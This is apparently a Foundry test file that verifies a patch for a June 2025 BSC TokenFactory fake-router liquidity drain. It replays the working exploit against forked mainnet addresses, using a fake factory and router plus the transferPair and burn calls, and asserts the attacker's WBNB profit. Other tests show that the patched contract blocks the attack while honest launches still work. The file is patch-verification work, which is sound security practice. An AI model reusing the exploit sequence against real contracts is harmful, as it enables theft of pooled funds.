// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the TokenFactory fake-router LP drain (BSC, June 2025).
//
// The fix (patch/fix.diff): createTokenAndAddLiquidity() requires the pair returned by the
// caller-supplied factory to hold the newly created token (token0() or token1()), so a launch
// can no longer register an unrelated pair whose LP TokenFactory happens to hold. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/TokenFactory.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs
// in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-06-TokenFactory_exp -vv

interface IPatchTokenFactory {
    struct TokenInfo {
        string name;
        string symbol;
        uint8 decimal;
        uint256 initialSupply;
        address pairAddress;
    }

    function fee() external view returns (uint256);
    function createTokenAndAddLiquidity(
        TokenInfo memory tokenInfo,
        uint256 ethAmount,
        address swapRouter,
        address swapFactory,
        address weth
    ) external payable returns (address tokenAddress, address pairAddress);
    function transferPair(address tokenAddress, address to) external;
    function tokenToWallet(address tokenAddress) external view returns (address);
    function tokenToInfo(address tokenAddress)
        external
        view
        returns (string memory, string memory, uint8, uint256, address pairAddress);
}

interface IPatchERC20 {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
}

interface IPatchWBNB is IPatchERC20 {
    function deposit() external payable;
}

interface IPatchPancakeFactory {
    function getPair(address tokenA, address tokenB) external view returns (address);
    function createPair(address tokenA, address tokenB) external returns (address);
}

interface IPatchPancakePair is IPatchERC20 {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function mint(address to) external returns (uint256 liquidity);
    function burn(address to) external returns (uint256 amount0, uint256 amount1);
}

address constant P_ATTACKER = 0xc49F2938327aa2cDc3F2f89Ed17b54B3671F05DE;
IPatchTokenFactory constant P_TOKEN_FACTORY = IPatchTokenFactory(0xe4997f98E84C1891e7b57069e177fcCF5f4F6094);
IPatchPancakePair constant P_HODOGE_WBNB_PAIR = IPatchPancakePair(0xda4f7E39Ef7E4e243b7fC8C980B5E8D794D84F5d);
IPatchWBNB constant P_WBNB = IPatchWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
IPatchPancakeFactory constant P_PANCAKE_FACTORY = IPatchPancakeFactory(0xcA143Ce32Fe78f1f7019d7d551a6402fC5350c73);
// The fake token the vulnerable run creates (test/TokenFactory_exp.sol, output.txt).
address constant P_FAKE_TOKEN_VULN = 0x13Ca9Ec8bF9be4865f18cA8C62CeaE84d0B4BED0;

/// The attacker's helpers from test/TokenFactory_exp.sol (same code, renamed).
contract PatchFakeFactory {
    address private immutable pair;

    constructor(address pair_) {
        pair = pair_;
    }

    function getPair(address, address) external view returns (address) {
        return pair;
    }
}

contract PatchFakeRouter {
    function addLiquidityETH(address, uint256, uint256, uint256, address, uint256)
        external
        payable
        returns (uint256 amountToken, uint256 amountETH, uint256 liquidity)
    {
        return (0, 0, 0);
    }
}

/// Stand-in for PancakeRouter.addLiquidityETH (the router is not in the PoC's sparse fork
/// state): creates the pair on the REAL PancakeFactory, moves the tokens and the wrapped BNB
/// into it and mints the LP to `to`, exactly what the router does for a first deposit.
contract HonestRouter {
    function addLiquidityETH(address token, uint256 amountTokenDesired, uint256, uint256, address to, uint256)
        external
        payable
        returns (uint256 amountToken, uint256 amountETH, uint256 liquidity)
    {
        address pair = P_PANCAKE_FACTORY.getPair(token, address(P_WBNB));
        if (pair == address(0)) pair = P_PANCAKE_FACTORY.createPair(token, address(P_WBNB));
        IPatchERC20(token).transferFrom(msg.sender, pair, amountTokenDesired);
        P_WBNB.deposit{value: msg.value}();
        P_WBNB.transfer(pair, msg.value);
        liquidity = IPatchPancakePair(pair).mint(to);
        return (amountTokenDesired, msg.value, liquidity);
    }
}

contract TokenFactoryPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe4997f98e84c1891e7b57069e177fccf5f4f6094.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 51_101_790);
        vm.label(P_ATTACKER, "Attacker");
        vm.label(address(P_TOKEN_FACTORY), "TokenFactory");
        vm.label(address(P_HODOGE_WBNB_PAIR), "HODOGE/WBNB Pair");
        vm.label(address(P_WBNB), "WBNB");
        // The committed anvil state stores a one-byte placeholder code (0x00) at the address the
        // attack tx's CREATE2 gives the fake token (it was empty before that tx), which makes
        // TokenFactory's create2 collide ("deploy failed"). Restore the pre-attack empty account.
        vm.etch(P_FAKE_TOKEN_VULN, "");
    }

    function _applyPatch() internal {
        vm.etch(address(P_TOKEN_FACTORY), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _tokenInfo(string memory name, uint256 supply) internal pure returns (IPatchTokenFactory.TokenInfo memory) {
        return IPatchTokenFactory.TokenInfo({name: name, symbol: name, decimal: 18, initialSupply: supply, pairAddress: address(0)});
    }

    /// Control: the unpatched TokenFactory records the victim pair and the attacker redeems its stuck LP.
    function test_vulnerable_stuckLpDrained() public {
        uint256 stuckLp = P_HODOGE_WBNB_PAIR.balanceOf(address(P_TOKEN_FACTORY));
        uint256 wbnbBefore = P_WBNB.balanceOf(P_ATTACKER);
        uint256 fee = P_TOKEN_FACTORY.fee();
        deal(P_ATTACKER, fee);

        // The helpers are deployed by the test contract: the attacker's next CREATE address is
        // the real attack contract's, which the committed state also holds as a placeholder.
        PatchFakeRouter fakeRouter = new PatchFakeRouter();
        PatchFakeFactory fakeFactory = new PatchFakeFactory(address(P_HODOGE_WBNB_PAIR));
        vm.startPrank(P_ATTACKER);
        (address fakeToken, address recordedPair) = P_TOKEN_FACTORY.createTokenAndAddLiquidity{value: fee}(
            _tokenInfo("USDT", 1 ether), 0, address(fakeRouter), address(fakeFactory), address(P_WBNB)
        );
        P_TOKEN_FACTORY.transferPair(fakeToken, address(P_HODOGE_WBNB_PAIR));
        P_HODOGE_WBNB_PAIR.burn(P_ATTACKER);
        vm.stopPrank();

        uint256 profit = P_WBNB.balanceOf(P_ATTACKER) - wbnbBefore;
        emit log_named_uint("vulnerable: TokenFactory stuck HODOGE/WBNB LP before", stuckLp);
        emit log_named_address("vulnerable: pair recorded for the fake token", recordedPair);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        assertEq(recordedPair, address(P_HODOGE_WBNB_PAIR), "victim pair recorded as the fake token's pair");
        assertGt(profit, 0.9 ether, "attacker redeems the stuck LP");
        assertEq(P_HODOGE_WBNB_PAIR.balanceOf(address(P_TOKEN_FACTORY)), 0, "stuck LP gone");
    }

    /// The patched TokenFactory refuses to register the victim pair; the rest of the attack has nothing to work with.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 stuckLp = P_HODOGE_WBNB_PAIR.balanceOf(address(P_TOKEN_FACTORY));
        uint256 wbnbBefore = P_WBNB.balanceOf(P_ATTACKER);
        uint256 pairWbnbBefore = P_WBNB.balanceOf(address(P_HODOGE_WBNB_PAIR));
        assertGt(stuckLp, 0);
        uint256 fee = P_TOKEN_FACTORY.fee();
        deal(P_ATTACKER, fee);

        // The helpers are deployed by the test contract: the attacker's next CREATE address is
        // the real attack contract's, which the committed state also holds as a placeholder.
        PatchFakeRouter fakeRouter = new PatchFakeRouter();
        PatchFakeFactory fakeFactory = new PatchFakeFactory(address(P_HODOGE_WBNB_PAIR));
        vm.startPrank(P_ATTACKER);
        IPatchTokenFactory.TokenInfo memory info = _tokenInfo("USDT", 1 ether);
        vm.expectRevert(bytes("Pair does not contain token"));
        P_TOKEN_FACTORY.createTokenAndAddLiquidity{value: fee}(
            info, 0, address(fakeRouter), address(fakeFactory), address(P_WBNB)
        );
        // The same follow-up calls as the Playground's call script: no token was registered,
        // so transferPair() has no creator to match and burn() finds no LP in the pair.
        vm.expectRevert(bytes("Not authorized"));
        P_TOKEN_FACTORY.transferPair(P_FAKE_TOKEN_VULN, address(P_HODOGE_WBNB_PAIR));
        vm.expectRevert(bytes("Pancake: INSUFFICIENT_LIQUIDITY_BURNED"));
        P_HODOGE_WBNB_PAIR.burn(P_ATTACKER);
        vm.stopPrank();

        emit log_named_uint("patched: TokenFactory stuck HODOGE/WBNB LP after", P_HODOGE_WBNB_PAIR.balanceOf(address(P_TOKEN_FACTORY)));
        emit log_named_decimal_uint("patched: attacker WBNB change", P_WBNB.balanceOf(P_ATTACKER) - wbnbBefore, 18);
        assertEq(P_HODOGE_WBNB_PAIR.balanceOf(address(P_TOKEN_FACTORY)), stuckLp, "stuck LP stays in TokenFactory");
        assertEq(P_WBNB.balanceOf(P_ATTACKER), wbnbBefore, "attacker gains no WBNB");
        assertEq(P_WBNB.balanceOf(address(P_HODOGE_WBNB_PAIR)), pairWbnbBefore, "pair reserves untouched");
    }

    /// The patch keeps honest launches working: a real PancakeSwap pair is accepted, recorded,
    /// and its LP (and only its LP) can be reclaimed by the creator.
    function test_patched_honestLaunchAndTransferPair() public {
        _applyPatch();
        address alice = makeAddr("alice");
        HonestRouter router = new HonestRouter();
        uint256 fee = P_TOKEN_FACTORY.fee();
        uint256 stuckLp = P_HODOGE_WBNB_PAIR.balanceOf(address(P_TOKEN_FACTORY));
        vm.deal(alice, 1 ether + fee);

        vm.prank(alice);
        (address token, address pair) = P_TOKEN_FACTORY.createTokenAndAddLiquidity{value: 1 ether + fee}(
            _tokenInfo("ALICE", 1_000_000 ether), 1 ether, address(router), address(P_PANCAKE_FACTORY), address(P_WBNB)
        );

        assertEq(pair, P_PANCAKE_FACTORY.getPair(token, address(P_WBNB)), "real pair of the new token");
        assertTrue(IPatchPancakePair(pair).token0() == token || IPatchPancakePair(pair).token1() == token);
        (,,,, address recorded) = P_TOKEN_FACTORY.tokenToInfo(token);
        assertEq(recorded, pair, "pair recorded");
        assertEq(P_TOKEN_FACTORY.tokenToWallet(token), alice, "alice is the creator");
        uint256 lp = IPatchPancakePair(pair).balanceOf(address(P_TOKEN_FACTORY));
        assertGt(lp, 0, "TokenFactory holds the launch LP");
        emit log_named_uint("patched: launch LP held by TokenFactory", lp);

        vm.prank(alice);
        P_TOKEN_FACTORY.transferPair(token, alice);
        assertEq(IPatchPancakePair(pair).balanceOf(alice), lp, "creator reclaims her LP");
        assertEq(IPatchPancakePair(pair).balanceOf(address(P_TOKEN_FACTORY)), 0);
        assertEq(P_HODOGE_WBNB_PAIR.balanceOf(address(P_TOKEN_FACTORY)), stuckLp, "unrelated LP untouched");
    }
}
